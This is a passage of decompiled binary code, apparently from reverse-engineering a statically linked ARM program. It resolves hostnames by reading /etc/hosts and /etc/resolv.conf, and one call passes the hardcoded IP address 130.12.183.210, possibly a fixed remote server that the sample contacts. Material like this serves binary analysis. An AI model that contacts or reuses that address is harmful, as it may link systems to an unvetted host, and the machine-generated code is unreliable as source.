        pbVar9 = pbVar9 + 1;
        bVar28 = *pbVar9;
      }
      uVar10 = FUN_00037a14(pbVar9,&local_ac,10);
      pbVar3 = local_ac;
    } while (((uVar10 & 0xffff0000) != 0) || (local_ac == pbVar9));
    bVar28 = *local_ac;
    if (bVar28 == 0) {
      bVar14 = 0;
      pbVar9 = &DAT_00010629;
    }
    else {
      iVar7 = 0;
      bVar14 = bVar28;
      do {
        iVar19 = iVar7;
        if ((bVar14 != (&DAT_00010629)[iVar19]) || ((&DAT_00010629)[iVar19] == 0 || iVar19 == 3)) {
          pbVar9 = &DAT_00010629 + iVar19;
          goto LAB_0002b394;
        }
        bVar14 = local_ac[iVar19 + 1];
        iVar7 = iVar19 + 1;
      } while (bVar14 != 0);
      bVar14 = 0;
      pbVar9 = &DAT_0001062a + iVar19;
    }
LAB_0002b394:
    if (bVar14 == *pbVar9) {
      if (uVar16 == 6) goto LAB_0002b238;
      iVar7 = iVar24 * 4;
      iVar24 = iVar24 + 1;
      *(short *)(local_b2 + iVar7 + -2) = (short)uVar10;
      (local_b2 + iVar7)[0] = 0x11;
      (local_b2 + iVar7)[1] = 2;
    }
    if (bVar28 == 0) {
      bVar28 = 0;
      pbVar9 = &DAT_0001062e;
    }
    else {
      iVar7 = 0;
      do {
        iVar19 = iVar7;
        if ((bVar28 != (&DAT_0001062e)[iVar19]) || ((&DAT_0001062e)[iVar19] == 0 || iVar19 == 3)) {
          pbVar9 = &DAT_0001062e + iVar19;
          goto LAB_0002b428;
        }
        bVar28 = pbVar3[iVar19 + 1];
        iVar7 = iVar19 + 1;
      } while (bVar28 != 0);
      pbVar9 = &DAT_0001062f + iVar19;
      bVar28 = 0;
    }
LAB_0002b428:
    if ((bVar28 == *pbVar9) && (uVar16 != 0x11)) {
      iVar7 = iVar24 * 4;
      iVar24 = iVar24 + 1;
      *(short *)(local_b2 + iVar7 + -2) = (short)uVar10;
      (local_b2 + iVar7)[0] = 6;
      (local_b2 + iVar7)[1] = 1;
    }
    goto LAB_0002b238;
  }
  if ((uVar10 & 0xffff0000) != 0) {
    return -8;
  }
  iVar24 = 0;
  uVar2 = (undefined2)uVar10;
  if (uVar16 != 0x11) {
    iVar24 = 1;
    local_b2[0] = 6;
    local_b2[1] = 1;
    local_b4 = uVar2;
    if (uVar16 == 6) goto LAB_0002b4dc;
  }
  iVar23 = iVar24 * 4;
  iVar24 = iVar24 + 1;
  *(undefined2 *)(local_b2 + iVar23 + -2) = uVar2;
  (local_b2 + iVar23)[0] = 0x11;
  (local_b2 + iVar23)[1] = 2;
LAB_0002b4dc:
  iVar6 = FUN_0002be18(local_5f4,auStack_6f8,"130.12.183.210",uVar18,uVar15);
  iVar23 = iVar6;
  if (-1 < iVar6) {
    iVar23 = -5;
  }
  if (-1 < iVar6 && !bVar27) {
    iVar19 = iVar6 * iVar24;
    iVar23 = FUN_000384f8(auStack_6f8);
    iVar7 = FUN_00029034(1,iVar23 + 1 + iVar19 * 0x44);
    if (iVar7 == 0) {
      iVar23 = -10;
    }
    else {
      if (iVar23 == 0) {
        iVar22 = 0;
      }
      else {
        iVar22 = iVar7 + iVar19 * 0x44;
        FUN_00022918(iVar22,auStack_6f8,iVar23 + 1);
      }
      if (iVar6 != 0) {
        iVar23 = 0;
        iVar20 = 0;
        do {
          puVar26 = (undefined2 *)(iVar7 + 0x40 + iVar20 * 0x44);
          iVar17 = iVar24;
          pbVar9 = local_b2;
          do {
            iVar13 = local_5f4[iVar23 * 7];
            uVar21 = 0x1c;
            *(uint *)(puVar26 + -0x1a) = (uint)*pbVar9;
            if (iVar13 == 2) {
              uVar21 = 0x10;
            }
            bVar28 = pbVar9[1];
            *(undefined2 **)(puVar26 + -0x16) = puVar26 + -0x10;
            *(int *)(puVar26 + -0x14) = iVar22;
            *(undefined4 *)(puVar26 + -0x12) = 0;
            *(undefined4 *)(puVar26 + -0x20) = 0;
            *puVar26 = (short)iVar20;
            *(int *)(puVar26 + -0x1e) = iVar13;
            *(uint *)(puVar26 + -0x1c) = (uint)bVar28;
            *(undefined4 *)(puVar26 + -0x18) = uVar21;
            if (iVar20 != 0) {
              *(undefined2 **)(puVar26 + -0x34) = puVar26 + -0x20;
            }
            iVar13 = local_5f4[iVar23 * 7];
            if (iVar13 == 10) {
              uVar1 = *(ushort *)(pbVar9 + -2);
              puVar26[-0x10] = 10;
              uVar21 = 0x10;
              puVar26[-0xf] = uVar1 << 8 | uVar1 >> 8;
              *(int *)(puVar26 + -4) = local_5f4[iVar23 * 7 + 1];
              iVar13 = -0x18;
LAB_0002b6d8:
              FUN_00022918((int)puVar26 + iVar13,auStack_5ec + iVar23 * 0x1c,uVar21);
            }
            else if (iVar13 == 2) {
              uVar1 = *(ushort *)(pbVar9 + -2);
              puVar26[-0x10] = 2;
              uVar21 = 4;
              puVar26[-0xf] = uVar1 << 8 | uVar1 >> 8;
              iVar13 = -0x1c;
              goto LAB_0002b6d8;
            }
            pbVar9 = pbVar9 + 4;
            puVar26 = puVar26 + 0x22;
            iVar17 = iVar17 + -1;
            iVar20 = iVar20 + 1;
          } while (iVar17 != 0);
          iVar23 = iVar23 + 1;
        } while (iVar23 != iVar6);
      }
      *param_2 = iVar7;
      *(short *)(iVar7 + 0x42) = (short)iVar19;
      iVar23 = 0;
    }
  }
  return iVar23;
LAB_0002b4b0:
  (**(code **)(iVar6 + 0xc))(iVar6);
  if (iVar24 < 1) {
    return -8;
  }
  goto LAB_0002b4dc;
}

// ---- FUN_0002be18 @ 0002be18 ----

int FUN_0002be18(int *param_1,undefined1 *param_2,int param_3,int param_4,uint param_5)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  char *pcVar10;
  undefined4 *puVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  byte *pbVar16;
  int iVar17;
  int *piVar18;
  int iVar19;
  byte *pbVar20;
  byte *pbVar21;
  byte *pbVar22;
  uint uVar23;
  int *piVar24;
  undefined1 *puVar25;
  byte *pbVar26;
  uint uVar27;
  bool bVar28;
  bool bVar29;
  undefined4 uVar30;
  undefined4 uVar31;
  undefined4 uVar32;
  undefined4 uVar33;
  undefined8 uVar34;
  undefined8 uVar35;
  int local_864;
  int local_85c;
  int *local_854;
  undefined4 local_850;
  undefined4 uStack_84c;
  undefined4 local_848;
  undefined4 local_844;
  undefined4 uStack_840;
  undefined4 auStack_83c [2];
  undefined4 uStack_834;
  undefined4 uStack_830;
  undefined4 local_448;
  uint local_444;
  undefined4 local_440 [3];
  undefined1 auStack_434 [4];
  int local_430;
  undefined4 uStack_42c;
  undefined4 local_244 [21];
  int local_1f0;
  uint local_1ec;
  uint local_1e8;
  uint local_1e4;
  undefined4 local_1e0;
  undefined4 uStack_1dc;
  undefined4 uStack_1d0;
  undefined4 uStack_1cc;
  byte *local_dc;
  undefined8 local_d8;
  undefined8 uStack_d0;
  
  *param_2 = 0;
  if (param_3 != 0) {
    iVar8 = FUN_00037b28(param_3,0,0xff);
    iVar17 = iVar8 - param_3;
    if (iVar8 == 0) {
      iVar17 = 0xff;
    }
    if (0xfd < iVar17 - 1U) {
      return -2;
    }
    FUN_00022918(param_2,param_3,iVar17 + 1);
  }
  iVar8 = param_4 + -10;
  if (param_4 + -10 != 0) {
    iVar8 = param_4;
  }
  uVar13 = param_5;
  iVar17 = param_4;
  if ((param_5 & 8) != 0) {
    uVar13 = param_5 - 8;
    iVar17 = iVar8;
  }
  if (param_4 == 10) {
    uVar13 = param_5;
  }
  if (param_3 == 0) {
    if ((uVar13 & 1) == 0) {
      local_864 = 0;
      if (iVar17 != 10) {
        *(undefined1 *)(param_1 + 2) = 0x7f;
        *param_1 = 2;
        param_1[1] = 0;
        local_864 = 1;
        *(undefined1 *)((int)param_1 + 0xb) = 1;
        *(undefined2 *)((int)param_1 + 9) = 0;
        param_1[3] = 0;
        param_1[4] = 0;
        param_1[5] = 0;
        param_1[6] = 0;
        if (iVar17 == 2) goto LAB_0002c1a8;
      }
      piVar18 = param_1 + local_864 * 7;
      *piVar18 = 10;
      *(undefined1 *)((int)piVar18 + 0x17) = 1;
      piVar18[6] = 0;
      piVar18[1] = 0;
      piVar18[2] = 0;
      piVar18[3] = 0;
      piVar18[4] = 0;
      piVar18 = (int *)((int)piVar18 + 0x13);
    }
    else {
      local_864 = 0;
      if (iVar17 != 10) {
        local_864 = 1;
        *param_1 = 2;
        param_1[1] = 0;
        param_1[2] = 0;
        param_1[3] = 0;
        param_1[4] = 0;
        param_1[6] = 0;
        param_1[5] = 0;
        if (iVar17 == 2) goto LAB_0002c1a8;
      }
      piVar24 = param_1 + local_864 * 7;
      *piVar24 = 10;
      piVar24[1] = 0;
      piVar24[2] = 0;
      piVar24[3] = 0;
      piVar24[4] = 0;
      piVar18 = piVar24 + 5;
      piVar24[6] = 0;
    }
    *piVar18 = 0;
    local_864 = local_864 + 1;
    goto LAB_0002c1a8;
  }
  local_864 = FUN_0002dab8(param_1,param_3,iVar17);
  if (local_864 == 0) {
    if ((uVar13 & 4) != 0) {
      return -2;
    }
    iVar8 = FUN_000384f8(param_3);
    iVar19 = FUN_00030930("/etc/hosts",&local_1e0,&local_850,0x408);
    if (iVar19 != 0) {
      iVar12 = 0;
      local_864 = 0;
      bVar29 = true;
      do {
        do {
LAB_0002bfd0:
          do {
            iVar9 = FUN_00030f04(&local_448,0x200,iVar19);
            if ((iVar9 == 0) || (0x2f < iVar12)) {
              (**(code **)(iVar19 + 0xc))(iVar19);
              if (iVar12 != 0) {
                local_864 = iVar12;
              }
              if (local_864 == 0) goto LAB_0002c82c;
              goto LAB_0002bed0;
            }
            pcVar10 = (char *)FUN_00038110(&local_448,0x23);
            puVar11 = &local_448;
            if (*pcVar10 == '#') {
              pcVar10[0] = '\n';
              pcVar10[1] = '\0';
            }
            do {
              puVar11 = (undefined4 *)FUN_0003894c((int)puVar11 + 1,param_3);
              if (puVar11 == (undefined4 *)0x0) goto LAB_0002bfd0;
            } while (((*(byte *)((int)puVar11 + -1) != 0x20) &&
                     (*(byte *)((int)puVar11 + -1) - 0xe < 0xfffffffb)) ||
                    ((*(byte *)((int)puVar11 + iVar8) != 0x20 &&
                     (*(byte *)((int)puVar11 + iVar8) - 0xe < 0xfffffffb))));
            pbVar26 = (byte *)&local_448;
            bVar1 = (byte)local_448;
            while ((uVar14 = (uint)bVar1, uVar14 != 0 && uVar14 != 0x20 &&
                   (uVar14 - 0xe < 0xfffffffb))) {
              pbVar26 = pbVar26 + 1;
              bVar1 = *pbVar26;
            }
            *pbVar26 = 0;
            iVar9 = FUN_0002dab8(param_1 + iVar12 * 7,&local_448,iVar17);
          } while (iVar9 == 0);
          if (iVar9 == 1) {
            iVar12 = iVar12 + 1;
          }
          else {
            local_864 = -5;
          }
          bVar28 = !bVar29;
          bVar29 = false;
        } while (bVar28);
        pbVar26 = pbVar26 + 1;
        do {
          pbVar21 = pbVar26;
          uVar14 = (uint)*pbVar21;
          pbVar22 = pbVar21;
          if (uVar14 == 0) goto LAB_0002c114;
          pbVar26 = pbVar21 + 1;
        } while ((uVar14 == 0x20) || (0xfffffffa < uVar14 - 0xe));
        do {
          if ((uVar14 == 0x20) || (0xfffffffa < uVar14 - 0xe)) break;
          pbVar22 = pbVar22 + 1;
          uVar14 = (uint)*pbVar22;
        } while (uVar14 != 0);
LAB_0002c114:
        *pbVar22 = 0;
        iVar9 = FUN_0002d128(pbVar21);
        bVar29 = true;
        if (iVar9 != 0) {
          FUN_00022918(param_2,pbVar21,pbVar22 + (1 - (int)pbVar21));
          bVar29 = false;
        }
      } while( true );
    }
    iVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
    if ((0x14 < *(uint *)(iVar8 + -0x5c)) ||
       ((1 << (*(uint *)(iVar8 + -0x5c) & 0xff) & 0x102004U) == 0)) {
      return -0xb;
    }
LAB_0002c82c:
    local_1e0 = local_1e0 & 0xffffff00;
    local_1e4 = 5;
    local_1e8 = 1;
    local_1ec = 2;
    pbVar26 = (byte *)FUN_00030930("/etc/resolv.conf",&local_d8,&local_448,0x100);
    if (pbVar26 == (byte *)0x0) {
      iVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
      if ((0x14 < *(uint *)(iVar8 + -0x5c)) ||
         ((1 << (*(uint *)(iVar8 + -0x5c) & 0xff) & 0x102004U) == 0)) {
        local_864 = -1;
        goto LAB_0002bed0;
      }
    }
    else {
      iVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
      local_85c = 0;
LAB_0002c8b8:
      iVar19 = FUN_00030f04(&local_850,0x100,pbVar26);
      if (iVar19 != 0) {
        pcVar10 = (char *)FUN_00038110(&local_850,10);
        if ((*pcVar10 != '\n') && ((*pbVar26 & 0x10) == 0)) {
          do {
            uVar14 = *(uint *)(pbVar26 + 0x4c);
            if (((int)uVar14 < 0) ||
               ((uVar14 != 0 && ((uVar14 & 0x3fffffff) == *(uint *)(iVar8 + -0x60))))) {
              pbVar22 = *(byte **)(pbVar26 + 4);
              if (pbVar22 == *(byte **)(pbVar26 + 8)) {
                uVar14 = FUN_00031040(pbVar26);
              }
              else {
                *(byte **)(pbVar26 + 4) = pbVar22 + 1;
                uVar14 = (uint)*pbVar22;
              }
            }
            else {
              uVar14 = FUN_000318ac(pbVar26);
            }
          } while ((uVar14 != 0xffffffff) && (uVar14 != 10));
          goto LAB_0002c8b8;
        }
        uVar14 = local_850 & 0xff;
        if (uVar14 == 0) {
          uVar23 = 0;
          pbVar22 = (byte *)"options";
        }
        else {
          uVar23 = uVar14;
          iVar19 = 0;
          do {
            iVar12 = iVar19;
            if ((uVar23 != (byte)"options"[iVar12]) || ((byte)"options"[iVar12] == 0 || iVar12 == 6)
               ) {
              pbVar22 = (byte *)("options" + iVar12);
              goto LAB_0002c9b4;
            }
            uVar23 = (uint)*(byte *)((int)&local_850 + iVar12 + 1);
            iVar19 = iVar12 + 1;
          } while (uVar23 != 0);
          uVar23 = 0;
          pbVar22 = (byte *)("options" + iVar12 + 1);
        }
LAB_0002c9b4:
        if ((uVar23 != *pbVar22) ||
           ((uStack_84c >> 0x18 != 0x20 && ((uStack_84c >> 0x18) - 0xe < 0xfffffffb)))) {
          if (uVar14 == 0) {
            uVar23 = 0;
            pbVar22 = (byte *)"nameserver";
          }
          else {
            uVar23 = uVar14;
            iVar19 = 0;
            do {
              iVar12 = iVar19;
              if ((uVar23 != (byte)"nameserver"[iVar12]) ||
                 ((byte)"nameserver"[iVar12] == 0 || iVar12 == 9)) {
                pbVar22 = (byte *)("nameserver" + iVar12);
                goto LAB_0002ca2c;
              }
              uVar23 = (uint)*(byte *)((int)&local_850 + iVar12 + 1);
              iVar19 = iVar12 + 1;
            } while (uVar23 != 0);
            uVar23 = 0;
            pbVar22 = (byte *)("nameserver" + iVar12 + 1);
          }
LAB_0002ca2c:
          if ((uVar23 == *pbVar22) &&
             ((local_848._2_1_ == 0x20 || (0xfffffffa < local_848._2_1_ - 0xe)))) {
            pbVar22 = (byte *)((int)&local_848 + 3);
            pbVar21 = (byte *)&local_844;
            if (local_85c < 3) {
              do {
                do {
                  pbVar16 = pbVar21;
                  pbVar20 = pbVar22;
                  uVar14 = (uint)*pbVar20;
                  pbVar21 = pbVar16 + 1;
                  pbVar22 = pbVar20 + 1;
                } while (uVar14 == 0x20);
              } while (0xfffffffa < uVar14 - 0xe);
              pbVar22 = pbVar20;
              if (uVar14 != 0) {
                do {
                  pbVar22 = pbVar16;
                  if ((uVar14 == 0x20) || (0xfffffffa < uVar14 - 0xe)) break;
                  pbVar22 = pbVar16 + 1;
                  uVar14 = (uint)*pbVar16;
                  pbVar16 = pbVar22;
                } while (uVar14 != 0);
                pbVar22 = pbVar22 + -1;
              }
              *pbVar22 = 0;
              local_dc = pbVar22;
              iVar19 = FUN_0002dab8(local_244 + local_85c * 7,pbVar20,0);
              if (0 < iVar19) {
                local_85c = local_85c + 1;
              }
            }
            goto LAB_0002c8b8;
          }
          if (uVar14 == 0) {
LAB_0002caf4:
            uVar14 = 0;
            pcVar10 = "search";
LAB_0002ccf8:
            if (uVar14 != (byte)*pcVar10) goto LAB_0002c8b8;
          }
          else {
            iVar19 = 0;
            uVar23 = uVar14;
            do {
              if ((uVar23 != (byte)"domain"[iVar19]) || ((byte)"domain"[iVar19] == 0 || iVar19 == 5)
                 ) goto LAB_0002ca98;
              uVar23 = (uint)*(byte *)((int)&local_850 + iVar19 + 1);
              iVar19 = iVar19 + 1;
            } while (uVar23 != 0);
            uVar23 = 0;
LAB_0002ca98:
            if (uVar23 != (byte)"domain"[iVar19]) {
              if (uVar14 == 0) goto LAB_0002caf4;
              iVar19 = 0;
              do {
                iVar12 = iVar19;
                if ((uVar14 != (byte)"search"[iVar12]) ||
                   ((byte)"search"[iVar12] == 0 || iVar12 == 5)) {
                  pcVar10 = "search" + iVar12;
                  goto LAB_0002ccf8;
                }
                uVar14 = (uint)*(byte *)((int)&local_850 + iVar12 + 1);
                iVar19 = iVar12 + 1;
              } while (uVar14 != 0);
              pcVar10 = "search" + iVar12 + 1;
              uVar14 = 0;
              goto LAB_0002ccf8;
            }
          }
          uVar14 = uStack_84c >> 0x10 & 0xff;
          pbVar22 = (byte *)((int)&uStack_84c + 3);
          if ((uVar14 == 0x20) || (0xfffffffa < uVar14 - 0xe)) {
            do {
              do {
                pbVar21 = pbVar22;
                pbVar22 = pbVar21 + 1;
              } while (*pbVar21 == 0x20);
            } while (0xfffffffa < *pbVar21 - 0xe);
            uVar14 = FUN_000384f8(pbVar21);
            if (uVar14 < 0x100) {
              FUN_00022918(&local_1e0,pbVar21,uVar14 + 1);
            }
          }
          goto LAB_0002c8b8;
        }
        iVar19 = FUN_0003894c(&local_850,"ndots:");
        if ((iVar19 != 0) &&
           (((pbVar22 = (byte *)(iVar19 + 6), *pbVar22 - 0x30 < 10 &&
             (uVar14 = FUN_00037a14(pbVar22,&local_dc,10), local_dc != pbVar22)) &&
            (local_1e8 = uVar14, 0xe < uVar14)))) {
          local_1e8 = 0xf;
        }
        iVar19 = FUN_0003894c(&local_850,"attempts:");
        if (((iVar19 != 0) && (pbVar22 = (byte *)(iVar19 + 9), *pbVar22 - 0x30 < 10)) &&
           ((uVar14 = FUN_00037a14(pbVar22,&local_dc,10), local_dc != pbVar22 &&
            (local_1ec = uVar14, 9 < uVar14)))) {
          local_1ec = 10;
        }
        iVar19 = FUN_0003894c(&local_850,"timeout:");
        if (iVar19 != 0) {
          pbVar22 = (byte *)(iVar19 + 8);
          uVar14 = (uint)*pbVar22;
          bVar29 = 0x2d < uVar14;
          bVar28 = uVar14 != 0x2e;
          if (bVar28) {
            uVar14 = uVar14 - 0x30;
            bVar29 = 8 < uVar14;
          }
          if (((!bVar29 || (!bVar28 || uVar14 == 9)) &&
              (uVar14 = FUN_00037a14(pbVar22,&local_dc,10), local_dc != pbVar22)) &&
             (local_1e4 = uVar14, 0x3b < uVar14)) {
            local_1e4 = 0x3c;
          }
        }
        goto LAB_0002c8b8;
      }
      (**(code **)(pbVar26 + 0xc))(pbVar26);
      if (local_85c != 0) goto LAB_0002cf3c;
    }
    FUN_0002dab8(local_244,"127.0.0.1",0);
    local_85c = 1;
LAB_0002cf3c:
    iVar8 = 0;
    uVar14 = 0;
    do {
      if (*(char *)(param_3 + iVar8) == '.') {
        uVar14 = uVar14 + 1;
      }
      else if (*(char *)(param_3 + iVar8) == '\0') goto LAB_0002cf6c;
      iVar8 = iVar8 + 1;
    } while( true );
  }
LAB_0002bed0:
  if (local_864 < 1) {
    if (local_864 != 0) {
      return local_864;
    }
    return -2;
  }
LAB_0002c1a8:
  if ((uVar13 & 8) != 0) {
    if ((uVar13 & 0x10) == 0) {
      iVar8 = 0;
      piVar18 = param_1;
LAB_0002c1c8:
      if (*piVar18 != 10) goto code_r0x0002c1d4;
      if (local_864 <= iVar8) {
        return 0;
      }
      iVar8 = local_864 - iVar8;
      iVar19 = 0;
      do {
        local_864 = iVar19;
        if (*piVar18 == 10) {
          iVar12 = piVar18[1];
          iVar9 = piVar18[2];
          iVar7 = piVar18[3];
          local_864 = iVar19 + 1;
          uVar34 = *(undefined8 *)(piVar18 + 3);
          uVar35 = *(undefined8 *)(piVar18 + 5);
          piVar24 = param_1 + iVar19 * 7;
          *piVar24 = *piVar18;
          piVar24[1] = iVar12;
          piVar24[4] = iVar9;
          piVar24[5] = iVar7;
          *(undefined8 *)(piVar24 + 3) = uVar34;
          *(undefined8 *)(piVar24 + 5) = uVar35;
        }
        piVar18 = piVar18 + 7;
        iVar8 = iVar8 + -1;
        iVar19 = local_864;
      } while (iVar8 != 0);
LAB_0002c254:
      if (local_864 < 1) {
        return local_864;
      }
    }
    piVar18 = param_1 + 5;
    iVar8 = local_864;
    do {
      if (piVar18[-5] == 2) {
        FUN_00022918(piVar18,piVar18 + -3,4);
        FUN_00022918(piVar18 + -3,&DAT_00011b98,0xc);
        piVar18[-5] = 10;
      }
      piVar18 = piVar18 + 7;
      iVar8 = iVar8 + -1;
    } while (iVar8 != 0);
  }
  if ((iVar17 != 2) && (1 < local_864)) {
    iVar8 = 0;
    piVar18 = param_1;
    do {
      if (*piVar18 != 2) {
        if (iVar8 == local_864) {
          return local_864;
        }
        iVar17 = coproc_movefrom_User_R_Thread_and_Process_ID();
        bVar1 = *(byte *)(iVar17 + -0x50);
        *(undefined1 *)(iVar17 + -0x50) = 1;
        uVar35 = DAT_00011488;
        uVar34 = DAT_00011480;
        uVar30 = 0;
        uVar31 = 0;
        uVar32 = 0;
        uVar33 = 0;
        iVar8 = 0;
        do {
          iVar19 = param_1[iVar8 * 7];
          local_444 = 0;
          local_430 = (param_1 + iVar8 * 7)[1];
          local_448 = 0xffff000a;
          local_d8 = uVar34;
          uStack_d0 = uVar35;
          local_850 = uVar30;
          uStack_84c = uVar31;
          local_844 = uVar30;
          uStack_840 = uVar31;
          auStack_83c[0] = uVar33;
          uStack_834 = uVar32;
          uStack_830 = uVar33;
          local_1e0 = uVar30;
          uStack_1dc = uVar31;
          uStack_1d0 = uVar32;
          uStack_1cc = uVar33;
          local_440[0] = uVar30;
          local_440[1] = uVar31;
          uStack_42c = uVar33;
          if (iVar19 == 10) {
            FUN_00022918(local_440,param_1 + iVar8 * 7 + 2,0x10);
            local_244[0] = 0x1c;
          }
          else {
            FUN_00022918(&local_848,&DAT_00011b98);
            piVar18 = param_1 + iVar8 * 7 + 2;
            FUN_00022918(auStack_434,piVar18,4);
            FUN_00022918(local_440,&DAT_00011b98,0xc);
            FUN_00022918(auStack_434,piVar18,4);
            FUN_00022918((uint)&local_d8 | 4,piVar18,4);
            local_244[0] = 0x10;
          }
          iVar12 = FUN_0002d98c(local_440);
          uVar13 = FUN_0002da08(local_440);
          bVar2 = *(byte *)(iVar12 + 0x12);
          cVar3 = *(char *)(iVar12 + 0x13);
          uVar14 = FUN_0002f198(iVar19,0x80002,0x11);
          if ((int)uVar14 < 0) {
            uVar27 = 0;
            uVar23 = 0;
          }
          else {
            software_interrupt(0);
            uVar27 = 0;
            if (uVar14 < 0xfffff001) {
              uVar23 = 0;
              if (uVar14 == 0) {
                software_interrupt(0);
                if (iVar19 == 2) {
                  FUN_00022918(auStack_83c,(uint)&local_1e0 | 4,4,0);
                }
                uVar15 = FUN_0002da08(&local_848);
                iVar19 = FUN_0002d98c(&local_848);
                uVar27 = 0x40000000;
                uVar23 = 0;
                if (uVar13 == uVar15) {
                  uVar27 = 0x60000000;
                }
                if (*(char *)(iVar19 + 0x13) == cVar3) {
                  uVar27 = uVar27 | 0x10000000;
                }
                do {
                  if (((uint)(*(byte *)((int)local_440 + (uVar23 >> 3)) ^
                             *(byte *)((int)&local_848 + (uVar23 >> 3))) << (uVar23 & 7) & 0x80) !=
                      0) goto LAB_0002c500;
                  uVar23 = uVar23 + 1;
                } while (uVar23 != 0x80);
                uVar23 = 0x80;
              }
            }
            else {
              uVar27 = 0;
              uVar23 = 0;
              *(uint *)(iVar17 + -0x5c) = -uVar14;
            }
LAB_0002c500:
            software_interrupt(0);
            uVar15 = uVar14 + 4;
            if (uVar14 + 4 != 0) {
              uVar15 = uVar14;
            }
            if (0xfffff000 < uVar15) {
              *(uint *)(iVar17 + -0x5c) = -uVar15;
            }
          }
          iVar19 = iVar8 + 1;
          param_1[iVar8 * 7 + 6] =
               0x30U - iVar8 | (uVar13 ^ 0xf) << 0x10 | (uint)bVar2 << 0x14 | uVar27 | uVar23 << 8;
          iVar8 = iVar19;
        } while (iVar19 != local_864);
        local_444 = 0;
        local_448 = 1;
        uVar13 = local_864 * 0x1c;
        if (uVar13 == 0) goto LAB_0002d0c4;
        iVar8 = 8;
        local_850 = 0x1c;
        uStack_84c = 0x1c;
        uVar14 = 0x1c;
        uVar23 = 0x1c;
        do {
          uVar27 = uVar14;
          uVar14 = uVar23 + uVar27 + 0x1c;
          *(uint *)((int)&local_850 + iVar8) = uVar14;
          iVar8 = iVar8 + 4;
          uVar23 = uVar27;
        } while (uVar14 < uVar13);
        uVar14 = 1;
        local_854 = param_1;
        if (param_1 < param_1 + local_864 * 7 + -7) {
          iVar8 = 1;
          uVar23 = 0;
          do {
            uVar13 = uVar13 - 0x1c;
            if ((uVar14 & 3) == 3) {
              FUN_000377bc(local_854,iVar8,&local_850);
              local_444 = uVar23 >> 2;
              uVar14 = uVar23 << 0x1e | uVar14 >> 2;
              iVar8 = iVar8 + 2;
            }
            else {
              uVar27 = iVar8 - 1;
              if ((uint)(&local_850)[uVar27] < uVar13) {
                FUN_000377bc(local_854,iVar8);
              }
              else {
                FUN_00037834(local_854,uVar14,uVar23,iVar8,0,&local_850);
              }
              if (iVar8 == 1) {
                local_444 = uVar23 << 1 | uVar14 >> 0x1f;
                uVar14 = uVar14 << 1;
                iVar8 = 0;
              }
              else {
                bVar29 = uVar27 < 0x20;
                if (!bVar29) {
                  uVar14 = 0;
                  uVar27 = iVar8 - 0x21;
                }
                iVar8 = 1;
                local_444 = *(int *)((uint)&local_448 | (uint)bVar29 << 2) << (uVar27 & 0xff) |
                            uVar14 >> (0x20 - uVar27 & 0xff);
                uVar14 = uVar14 << (uVar27 & 0xff);
              }
            }
            local_854 = local_854 + 7;
            uVar14 = uVar14 | 1;
            local_448 = uVar14;
            uVar23 = local_444;
          } while (local_854 < param_1 + local_864 * 7 + -7);
        }
        else {
          iVar8 = 1;
          uVar23 = 0;
        }
        FUN_00037834(local_854,uVar14,uVar23,iVar8,0,&local_850);
        if ((iVar8 == 1 && local_448 == 1) && (local_444 == 0)) goto LAB_0002d0c4;
        local_854 = local_854 + -7;
        do {
          if (iVar8 < 2) {
            iVar19 = local_448 - 1;
            bVar4 = (byte)iVar19;
            bVar5 = (byte)((uint)iVar19 >> 8);
            bVar6 = (byte)((uint)iVar19 >> 0x10);
            bVar2 = (byte)((uint)iVar19 >> 0x18);
            uVar14 = LZCOUNT((uint)(byte)((((((((bVar4 & 1) << 1 | bVar4 >> 1 & 1) << 1 |
                                              bVar4 >> 2 & 1) << 1 | bVar4 >> 3 & 1) << 1 |
                                            bVar4 >> 4 & 1) << 1 | bVar4 >> 5 & 1) << 1 |
                                          bVar4 >> 6 & 1) << 1 | bVar4 >> 7) << 0x18 |
                             (uint)(byte)((((((((bVar5 & 1) << 1 | bVar5 >> 1 & 1) << 1 |
                                              bVar5 >> 2 & 1) << 1 | bVar5 >> 3 & 1) << 1 |
                                            bVar5 >> 4 & 1) << 1 | bVar5 >> 5 & 1) << 1 |
                                          bVar5 >> 6 & 1) << 1 | bVar5 >> 7) << 0x10 |
                             (uint)(byte)((((((((bVar6 & 1) << 1 | bVar6 >> 1 & 1) << 1 |
                                              bVar6 >> 2 & 1) << 1 | bVar6 >> 3 & 1) << 1 |
                                            bVar6 >> 4 & 1) << 1 | bVar6 >> 5 & 1) << 1 |
                                          bVar6 >> 6 & 1) << 1 | bVar6 >> 7) << 8 |
                             (uint)(byte)((((((((bVar2 & 1) << 1 | bVar2 >> 1 & 1) << 1 |
                                              bVar2 >> 2 & 1) << 1 | bVar2 >> 3 & 1) << 1 |
                                            bVar2 >> 4 & 1) << 1 | bVar2 >> 5 & 1) << 1 |
                                          bVar2 >> 6 & 1) << 1 | bVar2 >> 7));
            uVar13 = local_444;
            if (uVar14 == 0) {
              bVar4 = (byte)local_444;
              bVar5 = (byte)(local_444 >> 8);
              bVar6 = (byte)(local_444 >> 0x10);
              bVar2 = (byte)(local_444 >> 0x18);
              iVar19 = LZCOUNT((uint)(byte)((((((((bVar4 & 1) << 1 | bVar4 >> 1 & 1) << 1 |
                                                bVar4 >> 2 & 1) << 1 | bVar4 >> 3 & 1) << 1 |
                                              bVar4 >> 4 & 1) << 1 | bVar4 >> 5 & 1) << 1 |
                                            bVar4 >> 6 & 1) << 1 | bVar4 >> 7) << 0x18 |
                               (uint)(byte)((((((((bVar5 & 1) << 1 | bVar5 >> 1 & 1) << 1 |
                                                bVar5 >> 2 & 1) << 1 | bVar5 >> 3 & 1) << 1 |
                                              bVar5 >> 4 & 1) << 1 | bVar5 >> 5 & 1) << 1 |
                                            bVar5 >> 6 & 1) << 1 | bVar5 >> 7) << 0x10 |
                               (uint)(byte)((((((((bVar6 & 1) << 1 | bVar6 >> 1 & 1) << 1 |
                                                bVar6 >> 2 & 1) << 1 | bVar6 >> 3 & 1) << 1 |
                                              bVar6 >> 4 & 1) << 1 | bVar6 >> 5 & 1) << 1 |
                                            bVar6 >> 6 & 1) << 1 | bVar6 >> 7) << 8 |
                               (uint)(byte)((((((((bVar2 & 1) << 1 | bVar2 >> 1 & 1) << 1 |
                                                bVar2 >> 2 & 1) << 1 | bVar2 >> 3 & 1) << 1 |
